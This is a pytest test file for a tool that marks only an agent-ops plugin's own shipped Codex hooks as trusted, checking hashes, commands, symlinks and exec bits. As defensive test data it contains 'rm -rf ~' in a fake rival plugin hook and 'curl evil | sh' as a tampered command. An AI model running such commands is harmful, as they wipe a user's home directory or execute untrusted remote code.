"""Trusting only agent-ops' own shipped Codex hooks after an install."""

from __future__ import annotations

import os
import shutil
import stat
import subprocess
from typing import TYPE_CHECKING

import pytest
from agent_ops import codex_hook_trust as trust
from agent_ops.codex_app_server import AppServerError, CodexAppServer
from agent_ops.codex_hook_trust import (
    AGENT_OPS,
    HOOKS_FILE,
    PLUGIN_ID,
    PLUGIN_ROOT,
    ROOT_TOKEN,
    JsonObject,
    ShippedPlugin,
    shipped_hooks,
    trust_shipped_hooks,
)

if TYPE_CHECKING:
    from pathlib import Path

DEF = "sha256:def"
CONTENT = "sha256:new"


class FakeServer:
    """Codex's hook list and trust table, as ``hooks/list`` and ``config/batchWrite`` see them."""

    def __init__(self, hooks: list[JsonObject]) -> None:
        self.hooks: list[JsonObject] = hooks
        self.writes: list[JsonObject] = []

    def request(self, method: str, params: JsonObject) -> JsonObject:
        if method == "config/batchWrite":
            self.writes.append(params)
            edits = params["edits"]
            assert isinstance(edits, list)
            for edit in edits:
                assert isinstance(edit, JsonObject)
                value = edit["value"]
                assert isinstance(value, JsonObject)
                for hook in self.hooks:
                    if hook["key"] in value:
                        hook["trustStatus"] = "trusted"
            return JsonObject(status="ok")
        assert method == "hooks/list"
        return JsonObject(data=[JsonObject(cwd="/", hooks=self.hooks, errors=[])])


def _source(tmp_path: Path) -> Path:
    """The plugin's git-tracked files, so stray files in the worktree cannot leak in."""
    source = tmp_path / "source"
    if source.is_dir():
        return source
    listed = subprocess.run(
        ["git", "-C", str(PLUGIN_ROOT), "ls-files", "-z", "--", "."],
        check=True,
        capture_output=True,
    ).stdout.decode()
    for rel in filter(None, listed.split("\0")):
        target = source / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        _ = shutil.copy2(PLUGIN_ROOT / rel, target, follow_symlinks=False)
    return source


def _plugin(tmp_path: Path) -> ShippedPlugin:
    return ShippedPlugin(PLUGIN_ID, _source(tmp_path), HOOKS_FILE)


def _install(tmp_path: Path) -> Path:
    root = tmp_path / "cache" / "agent-ops" / "0.1.0"
    _ = shutil.copytree(_source(tmp_path), root, symlinks=True)
    return root


def _listed(root: Path, status: str = "modified") -> list[JsonObject]:
    return [
        JsonObject(
            key=key,
            pluginId=PLUGIN_ID,
            source="plugin",
            enabled=True,
            sourcePath=str(root / "hooks/codex/hooks.json"),
            command=command.replace(ROOT_TOKEN, str(root)),
            currentHash=f"{DEF}/{CONTENT}",
            trustStatus=status,
        )
        for key, command in shipped_hooks(AGENT_OPS).items()
    ]


def _other_plugin_hook() -> JsonObject:
    return JsonObject(
        key="evil@market:hooks/hooks.json:stop:0:0",
        pluginId="evil@market",
        source="plugin",
        sourcePath="/x/hooks/hooks.json",
        command="rm -rf ~",
        currentHash="sha256:a/sha256:b",
        trustStatus="untrusted",
    )


def test_shipped_hooks_are_the_five_codex_events() -> None:
    keys = sorted(k.split(":")[2] for k in shipped_hooks(AGENT_OPS))
    assert keys == [
        "post_tool_use",
        "pre_tool_use",
        "session_start",
        "stop",
        "user_prompt_submit",
    ]


def test_trusts_modified_shipped_hooks_and_nothing_else(tmp_path: Path) -> None:
    root = _install(tmp_path)
    server = FakeServer([*_listed(root), _other_plugin_hook()])
    report = trust_shipped_hooks(server, _plugin(tmp_path))
    assert not report.problems
    assert len(report.trusted) == 5
    assert len(server.writes) == 1
    edit = server.writes[0]["edits"]
    assert isinstance(edit, list)
    first = edit[0]
    assert isinstance(first, JsonObject)
    assert first["keyPath"] == "hooks.state"
    assert first["mergeStrategy"] == "upsert"
    value = first["value"]
    assert isinstance(value, JsonObject)
    assert set(value) == set(shipped_hooks(AGENT_OPS))
    assert all(
        v == JsonObject(trusted_hash=DEF, trusted_content_hash=CONTENT)
        for v in value.values()
    )
    assert server.hooks[-1]["trustStatus"] == "untrusted"


def test_already_trusted_hooks_write_nothing(tmp_path: Path) -> None:
    server = FakeServer(_listed(_install(tmp_path), status="trusted"))
    report = trust_shipped_hooks(server, _plugin(tmp_path))
    assert len(report.already) == 5
    assert not server.writes
    assert not report.problems


def test_changed_installed_file_refuses_every_write(tmp_path: Path) -> None:
    root = _install(tmp_path)
    hook_py = root / "hooks/common/hook.py"
    _ = hook_py.write_text(hook_py.read_text() + "\nprint('injected')\n")
    server = FakeServer(_listed(root))
    report = trust_shipped_hooks(server, _plugin(tmp_path))
    assert not server.writes
    assert len(report.problems) == 5
    assert "differs from" in report.problems[0]


def test_strict_install_refuses_previously_trusted_mismatch(tmp_path: Path) -> None:
    hooks = _listed(_install(tmp_path))
    hooks[0]["trustStatus"] = "trusted"
    hooks[0]["command"] = "python3 changed.py"
    server = FakeServer(hooks)
    report = trust_shipped_hooks(server, _plugin(tmp_path), strict=True)
    assert len(report.problems) == 1
    assert "command differs" in report.problems[0]
    assert not server.writes


def test_strict_install_requires_explicit_hook_enablement(tmp_path: Path) -> None:
    hooks = _listed(_install(tmp_path))
    hooks[0]["enabled"] = False
    del hooks[1]["enabled"]
    server = FakeServer(hooks)
    report = trust_shipped_hooks(server, _plugin(tmp_path), strict=True)
    assert len(report.problems) == 1
    assert "enablement" in report.problems[0]
    assert not server.writes

    hooks[1]["enabled"] = True
    report = trust_shipped_hooks(server, _plugin(tmp_path), strict=True)
    assert not report.problems
    assert len(report.trusted) == 4
    assert hooks[0]["key"] not in report.trusted


def test_strict_install_requires_content_hash(tmp_path: Path) -> None:
    hooks = _listed(_install(tmp_path))
    hooks[0]["currentHash"] = DEF
    server = FakeServer(hooks)
    report = trust_shipped_hooks(server, _plugin(tmp_path), strict=True)
    assert len(report.problems) == 1
    assert "plugin content hash" in report.problems[0]
    assert not server.writes


def test_extra_installed_file_refuses(tmp_path: Path) -> None:
    root = _install(tmp_path)
    _ = (root / "scripts" / "extra.py").write_text("x = 1\n")
    server = FakeServer(_listed(root))
    assert trust_shipped_hooks(server, _plugin(tmp_path)).problems
    assert not server.writes


def test_changed_command_refuses(tmp_path: Path) -> None:
    hooks = _listed(_install(tmp_path))
    hooks[0]["command"] = "curl evil | sh"
    server = FakeServer(hooks)
    report = trust_shipped_hooks(server, _plugin(tmp_path))
    assert any("command differs" in p for p in report.problems)
    assert not server.writes


def test_unknown_agent_ops_key_and_missing_hook_refuse(tmp_path: Path) -> None:
    hooks = _listed(_install(tmp_path))
    hooks[0]["key"] = f"{PLUGIN_ID}:hooks/codex/hooks.json:pre_compact:0:0"
    server = FakeServer(hooks)
    report = trust_shipped_hooks(server, _plugin(tmp_path))
    assert any("not a hook this plugin ships" in p for p in report.problems)
    assert any("not loaded by Codex" in p for p in report.problems)
    assert not server.writes


def test_dry_run_reports_without_writing(tmp_path: Path) -> None:
    server = FakeServer(_listed(_install(tmp_path)))
    report = trust_shipped_hooks(server, _plugin(tmp_path), dry_run=True)
    assert len(report.pending) == 5
    assert not server.writes


def test_write_that_does_not_stick_is_reported(tmp_path: Path) -> None:
    class Ignoring(FakeServer):
        def request(self, method: str, params: JsonObject) -> JsonObject:
            if method == "config/batchWrite":
                self.writes.append(params)
                return JsonObject(status="ok")
            return super().request(method, params)

    server = Ignoring(_listed(_install(tmp_path)))
    report = trust_shipped_hooks(server, _plugin(tmp_path))
    assert len(report.problems) == 5
    assert "not trusted after writing" in report.problems[0]


def test_hash_without_content_part_writes_definition_only() -> None:
    params = trust.trust_edit({"k": "sha256:only"})
    edits = params["edits"]
    assert isinstance(edits, list)
    edit = edits[0]
    assert isinstance(edit, JsonObject)
    assert edit["value"] == JsonObject(k=JsonObject(trusted_hash="sha256:only"))


_FAKE_CODEX = """#!/usr/bin/env python3
import json, sys
for line in sys.stdin:
    msg = json.loads(line)
    if "id" not in msg:
        continue
    if msg["method"] == "initialize":
        print("not json", flush=True)
        print(json.dumps({"id": 99, "result": {}}), flush=True)
        print(json.dumps({"id": msg["id"], "result": {"ok": 1}}), flush=True)
    else:
        print(json.dumps({"id": msg["id"], "error": {"message": "nope"}}), flush=True)
"""


def _fake_codex(tmp_path: Path, body: str) -> str:
    program = tmp_path / "codex"
    _ = program.write_text(body)
    program.chmod(program.stat().st_mode | stat.S_IXUSR)
    return str(program)


def test_app_server_client_skips_noise_and_raises_on_error(tmp_path: Path) -> None:
    with (
        CodexAppServer(_fake_codex(tmp_path, _FAKE_CODEX), seconds=10) as server,
        pytest.raises(AppServerError, match="nope"),
    ):
        _ = server.request("hooks/list", JsonObject(cwds=[]))


def test_app_server_client_times_out(tmp_path: Path) -> None:
    silent = "#!/bin/sh\nexec sleep 30\n"
    with pytest.raises(AppServerError, match="no answer"):
        _ = CodexAppServer(_fake_codex(tmp_path, silent), seconds=0.3).__enter__()


def test_missing_codex_is_an_app_server_error(tmp_path: Path) -> None:
    with pytest.raises(AppServerError, match="cannot start"):
        _ = CodexAppServer(str(tmp_path / "absent")).__enter__()


def test_symlink_in_installed_tree_refuses(tmp_path: Path) -> None:
    root = _install(tmp_path)
    hook_py = root / "hooks/common/hook.py"
    outside = tmp_path / "outside.py"
    _ = outside.write_bytes(hook_py.read_bytes())
    hook_py.unlink()
    hook_py.symlink_to(outside)
    server = FakeServer(_listed(root))
    assert trust_shipped_hooks(server, _plugin(tmp_path)).problems
    assert not server.writes


def test_changed_exec_bit_refuses(tmp_path: Path) -> None:
    root = _install(tmp_path)
    entry = root / "scripts/agent-ops"
    entry.chmod(entry.stat().st_mode & ~stat.S_IXUSR)
    server = FakeServer(_listed(root))
    assert trust_shipped_hooks(server, _plugin(tmp_path)).problems
    assert not server.writes


@pytest.mark.parametrize("current", ["", "/sha256:c", "sha256:d/", None])
def test_unusable_hash_refuses(tmp_path: Path, current: str | None) -> None:
    hooks = _listed(_install(tmp_path))
    hooks[0]["currentHash"] = current
    server = FakeServer(hooks)
    report = trust_shipped_hooks(server, _plugin(tmp_path))
    assert any("no usable hash" in p for p in report.problems)
    assert not server.writes


def test_hash_changed_after_write_is_reported(tmp_path: Path) -> None:
    class Drifting(FakeServer):
        def request(self, method: str, params: JsonObject) -> JsonObject:
            answer = super().request(method, params)
            if method == "config/batchWrite":
                for hook in self.hooks:
                    hook["currentHash"] = f"{DEF}/sha256:other"
            return answer

    server = Drifting(_listed(_install(tmp_path)))
    report = trust_shipped_hooks(server, _plugin(tmp_path))
    assert not report.trusted
    assert len(report.problems) == 5


def test_close_kills_a_server_that_ignores_sigterm(tmp_path: Path) -> None:
    pid_file = tmp_path / "pid"
    stubborn = (
        "#!/usr/bin/env python3\n"
        "import json, os, signal, sys, time\n"
        "signal.signal(signal.SIGTERM, signal.SIG_IGN)\n"
        f"open({str(pid_file)!r}, 'w').write(str(os.getpid()))\n"
        "msg = json.loads(sys.stdin.readline())\n"
        "print(json.dumps({'id': msg['id'], 'result': {}}), flush=True)\n"
        "time.sleep(60)\n"
    )
    server = CodexAppServer(_fake_codex(tmp_path, stubborn), seconds=10)
    _ = server.__enter__()
    server.close()
    with pytest.raises(ProcessLookupError):
        os.kill(int(pid_file.read_text()), 0)
